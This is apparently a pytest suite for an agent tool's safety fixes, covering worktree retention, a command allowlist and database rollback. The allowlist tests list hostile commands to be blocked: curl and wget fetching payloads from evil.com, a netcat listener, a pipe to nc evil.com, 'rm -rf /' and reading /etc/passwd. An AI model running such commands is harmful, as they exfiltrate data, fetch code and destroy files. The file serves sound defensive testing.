"""Comprehensive test suite for Stage 0.1 Safety Fixes.

Covers:
- F-S2-P0-1: Safe, non-destructive worktree reconciliation (retention of dirty worktrees,
  retention of unintegrated commits, quarantine of unregistered dirty directories).
- F-S2-P0-2: Hardened command confinement (rejection of python -c, unapproved python -m,
  shell wrappers, and path traversal).
- Persistence transaction error boundaries and rollback guarantees.
"""

import os
import shutil
import subprocess
import pytest

from src.persistence.database import DatabaseManager
from src.persistence.repository import PersistenceRepository
from src.policies.confinement import is_command_permitted
from src.project.models import Project
from src.tasks.models import Task, TaskStatus
from src.worktree.manager import WorktreeManager
from src.worktree.models import (
    CleanupPolicy,
    IntegrationPolicy,
    WorktreeLifecycleState,
    WorktreeMetadata,
)


def _init_git_repo(path: str) -> str:
    """Helper to initialize a real git repository with initial commit and return default branch."""
    subprocess.run(["git", "init"], cwd=path, capture_output=True, check=True)
    subprocess.run(["git", "config", "user.email", "safety@example.com"], cwd=path, capture_output=True, check=True)
    subprocess.run(["git", "config", "user.name", "SafetyTester"], cwd=path, capture_output=True, check=True)

    readme = os.path.join(path, "README.md")
    with open(readme, "w", encoding="utf-8") as f:
        f.write("# Safety Test Repo\n")

    subprocess.run(["git", "add", "README.md"], cwd=path, capture_output=True, check=True)
    subprocess.run(["git", "commit", "-m", "initial commit"], cwd=path, capture_output=True, check=True)

    proc = subprocess.run(["git", "branch", "--show-current"], cwd=path, capture_output=True, text=True, check=True)
    return proc.stdout.strip() or "master"


@pytest.fixture
def test_env(tmp_path):
    repo_dir = tmp_path / "safety_repo"
    repo_dir.mkdir(parents=True, exist_ok=True)
    _init_git_repo(str(repo_dir))

    db_path = str(tmp_path / "safety.db")
    db_mgr = DatabaseManager(db_path=db_path)
    repo = PersistenceRepository(db_mgr)
    wt_mgr = WorktreeManager(repository=repo, allow_unauthorized_direct_merge_for_testing=True)

    project = Project(name="SafetyProject", root_path=str(repo_dir))
    repo.create_project(project)

    return str(repo_dir), repo, wt_mgr, project, db_path


# =============================================================================
# PART 1: F-S2-P0-1 Worktree Safety & Non-Destructive Reconciliation Tests
# =============================================================================

def test_dirty_orphaned_worktree_preserved_on_reconciliation(test_env):
    """Dirty worktree with uncommitted changes MUST NOT be deleted; it must be retained for diagnosis."""
    repo_dir, repo, wt_mgr, project, _ = test_env

    # 1. Allocate worktree and simulate work in progress
    wt = wt_mgr.allocate_worktree(repo_dir, "TASK-DIRTY-01", project_id=project.id)
    dirty_file = os.path.join(wt.worktree_path, "in_progress_feature.py")
    with open(dirty_file, "w", encoding="utf-8") as f:
        f.write("# Uncommitted important work\ndef run(): pass\n")

    # 2. Simulate process restart by creating fresh manager
    fresh_mgr = WorktreeManager(repository=repo)
    reconciled = fresh_mgr.reconcile_orphaned_worktrees(repo_dir)

    assert "TASK-DIRTY-01" in reconciled

    # 3. Verify physical worktree and uncommitted files STILL EXIST
    assert os.path.exists(wt.worktree_path)
    assert os.path.exists(dirty_file)
    with open(dirty_file, "r", encoding="utf-8") as f:
        assert "Uncommitted important work" in f.read()

    # 4. Verify SQLite metadata marked RETAINED_FOR_DIAGNOSIS
    meta = repo.get_worktree("TASK-DIRTY-01")
    assert meta is not None
    assert meta.lifecycle_state == WorktreeLifecycleState.RETAINED_FOR_DIAGNOSIS
    assert "dirty" in meta.retained_reason.lower() or "uncommitted" in meta.retained_reason.lower()


def test_unintegrated_commit_worktree_preserved_on_reconciliation(test_env):
    """Worktree with committed changes not yet merged to staging/target MUST NOT be deleted."""
    repo_dir, repo, wt_mgr, project, _ = test_env

    # 1. Allocate worktree, write changes, and commit them inside worktree
    wt = wt_mgr.allocate_worktree(repo_dir, "TASK-COMMITTED-01", project_id=project.id)
    feature_file = os.path.join(wt.worktree_path, "committed_feature.py")
    with open(feature_file, "w", encoding="utf-8") as f:
        f.write("# Committed feature\ndef feature(): return 42\n")

    ok, commit_sha, _ = wt_mgr.commit_worktree_changes("TASK-COMMITTED-01", "Add feature")
    assert ok is True

    # 2. Simulate restart before integration
    fresh_mgr = WorktreeManager(repository=repo)
    reconciled = fresh_mgr.reconcile_orphaned_worktrees(repo_dir)
    assert "TASK-COMMITTED-01" in reconciled

    # 3. Verify worktree directory and commits still exist
    assert os.path.exists(wt.worktree_path)
    proc = subprocess.run(["git", "log", "-1", "--format=%H"], cwd=wt.worktree_path, capture_output=True, text=True)
    assert proc.stdout.strip() == commit_sha

    # 4. Verify metadata marked RETAINED_FOR_DIAGNOSIS
    meta = repo.get_worktree("TASK-COMMITTED-01")
    assert meta.lifecycle_state == WorktreeLifecycleState.RETAINED_FOR_DIAGNOSIS
    assert "unintegrated" in meta.retained_reason.lower()


def test_unregistered_dirty_directory_quarantined_not_deleted(test_env):
    """An unregistered physical directory on disk in .aeo/worktrees containing files is quarantined, NOT deleted."""
    repo_dir, repo, wt_mgr, project, _ = test_env

    base_wt_dir = os.path.join(repo_dir, ".aeo", "worktrees")
    os.makedirs(base_wt_dir, exist_ok=True)
    orphan_path = os.path.join(base_wt_dir, "orphan_unregistered")
    os.makedirs(orphan_path, exist_ok=True)

    orphan_file = os.path.join(orphan_path, "precious_code.py")
    with open(orphan_file, "w", encoding="utf-8") as f:
        f.write("# Critical unsynced work\n")

    # Run reconciliation
    fresh_mgr = WorktreeManager(repository=repo)
    reconciled = fresh_mgr.reconcile_orphaned_worktrees(repo_dir)

    # Must NOT have been deleted; must be quarantined
    assert not os.path.exists(orphan_path)  # Moved out of base worktrees
    quarantine_base = os.path.join(repo_dir, ".aeo", "quarantine")
    assert os.path.exists(quarantine_base)
    quarantine_entries = os.listdir(quarantine_base)
    assert len(quarantine_entries) >= 1

    # Verify file content is intact inside quarantine
    quarantined_sub = os.path.join(quarantine_base, quarantine_entries[0])
    quarantined_file = os.path.join(quarantined_sub, "precious_code.py")
    assert os.path.exists(quarantined_file)
    with open(quarantined_file, "r", encoding="utf-8") as f:
        assert "# Critical unsynced work" in f.read()


def test_clean_integrated_worktree_pruned_safely(test_env):
    """A clean, fully integrated worktree is safely pruned when PRUNE_COMPLETED policy is executed."""
    repo_dir, repo, wt_mgr, project, _ = test_env

    wt = wt_mgr.allocate_worktree(repo_dir, "TASK-CLEAN-01", project_id=project.id)
    feature_file = os.path.join(wt.worktree_path, "clean_feature.py")
    with open(feature_file, "w", encoding="utf-8") as f:
        f.write("# Fully clean\n")

    wt_mgr.commit_worktree_changes("TASK-CLEAN-01", "clean commit")
    integ_res = wt_mgr.integrate_task("TASK-CLEAN-01", repo_dir, policy=IntegrationPolicy.DIRECT_MERGE)
    assert integ_res.success is True

    # Now clean up with PRUNE_COMPLETED
    ok, msg = wt_mgr.cleanup_worktree("TASK-CLEAN-01", repo_dir, policy=CleanupPolicy.PRUNE_COMPLETED)
    assert ok is True
    assert not os.path.exists(wt.worktree_path)

    meta = repo.get_worktree("TASK-CLEAN-01")
    assert meta.lifecycle_state == WorktreeLifecycleState.CLEANED_UP


def test_reconciliation_is_idempotent(test_env):
    """Running reconcile_orphaned_worktrees repeatedly is idempotent and produces consistent state."""
    repo_dir, repo, wt_mgr, project, _ = test_env

    wt = wt_mgr.allocate_worktree(repo_dir, "TASK-IDEMPOTENT-01", project_id=project.id)
    with open(os.path.join(wt.worktree_path, "code.py"), "w", encoding="utf-8") as f:
        f.write("# Code\n")

    fresh_mgr = WorktreeManager(repository=repo)
    reconciled1 = fresh_mgr.reconcile_orphaned_worktrees(repo_dir)
    assert "TASK-IDEMPOTENT-01" in reconciled1

    # Second pass
    reconciled2 = fresh_mgr.reconcile_orphaned_worktrees(repo_dir)
    meta = repo.get_worktree("TASK-IDEMPOTENT-01")
    assert meta.lifecycle_state == WorktreeLifecycleState.RETAINED_FOR_DIAGNOSIS
    assert os.path.exists(wt.worktree_path)


# =============================================================================
# PART 2: F-S2-P0-2 Command Allowlist Hardening Tests
# =============================================================================

@pytest.mark.parametrize(
    "forbidden_cmd,expected_substring",
    [
        ("python -c 'import os; os.system(\"calc\")'", "strictly prohibited"),
        ('python -c "print(1)"', "strictly prohibited"),
        ("python -c \"import urllib.request; urllib.request.urlopen('http://evil.com')\"", "strictly prohibited"),
        ("python -m pip install requests", "not in the approved module allowlist"),
        ("python -m http.server 8080", "not in the approved module allowlist"),
        ("python -m pydoc -p 8080", "not in the approved module allowlist"),
        ("python", "interactive python shell execution is prohibited"),
        ("python ../../../secret.py", "path traversal in script path"),
        ("python script.sh", "must be a python (.py) file"),
        ("cmd.exe /c python -m pytest", "shell wrapper"),
        ("powershell -Command pytest", "shell wrapper"),
        ("bash -c 'pytest'", "shell wrapper"),
        ("curl https://evil.com/payload.sh", "network utility"),
        ("wget https://evil.com/payload.sh", "network utility"),
        ("nc -lvp 4444", "network utility"),
        ("pytest; rm -rf /", "destructive pattern"),
        ("pytest && cat /etc/passwd", "shell chaining"),
        ("pytest | nc evil.com 80", "shell chaining"),
        ("pytest > output.txt", "shell chaining or subshell operators"),
    ],
)
def test_hardened_allowlist_blocks_exploits(forbidden_cmd, expected_substring):
    """Verifies that all command injection vectors and allowlist bypasses are blocked."""
    permitted, reason = is_command_permitted(forbidden_cmd)
    assert permitted is False, f"Command '{forbidden_cmd}' was unexpectedly permitted!"
    assert expected_substring.lower() in reason.lower(), f"Expected '{expected_substring}' in reason '{reason}'"


@pytest.mark.parametrize(
    "approved_cmd",
    [
        "pytest",
        "pytest tests/test_core.py -v",
        "pytest -s -q --tb=short",
        "python -m pytest",
        "python -m pytest tests/test_core.py",
        "python -m pytest path/to/nested_test.py",
        "python run_tests.py",
        "ruff check .",
        "black --check src",
        "git status",
        "git diff HEAD",
        "git log -n 5 --oneline",
        "git add src/",
        "git commit -m 'feat: update code'",
    ],
)
def test_hardened_allowlist_permits_safe_commands(approved_cmd):
    """Verifies that standard, approved engineering commands continue to pass policy."""
    permitted, reason = is_command_permitted(approved_cmd)
    assert permitted is True, f"Approved command '{approved_cmd}' was blocked: {reason}"
    assert "matched allowed rule" in reason


# =============================================================================
# PART 3: SQLite Persistence Transaction Error Boundaries
# =============================================================================

def test_sqlite_transaction_rolls_back_on_write_failure(tmp_path):
    """A write failure inside DatabaseManager.transaction rolls back cleanly and raises an explicit error."""
    db_file = str(tmp_path / "rollback_test.db")
    db_mgr = DatabaseManager(db_path=db_file)
    repo = PersistenceRepository(db_mgr)

    project = Project(name="RollbackProject", root_path=str(tmp_path))
    repo.create_project(project)

    task1 = Task(project_id=project.id, title="Task One")
    repo.create_task(task1)
    assert repo.get_task(task1.id) is not None

    # Attempt a multi-statement transaction that fails halfway
    with pytest.raises(RuntimeError, match="Simulated crash during write"):
        with db_mgr.transaction() as conn:
            cur = conn.cursor()
            cur.execute(
                "UPDATE tasks SET status = ? WHERE id = ?",
                (TaskStatus.COMPLETED.value, task1.id),
            )
            # Raise exception before transaction exit
            raise RuntimeError("Simulated crash during write operation")

    # Verify task status was NOT updated (rolled back to original PENDING)
    reloaded_task = repo.get_task(task1.id)
    assert reloaded_task is not None
    assert reloaded_task.status == TaskStatus.PENDING

    # Verify subsequent writes succeed normally
    task2 = Task(project_id=project.id, title="Task Two")
    repo.create_task(task2)
    assert repo.get_task(task2.id) is not None
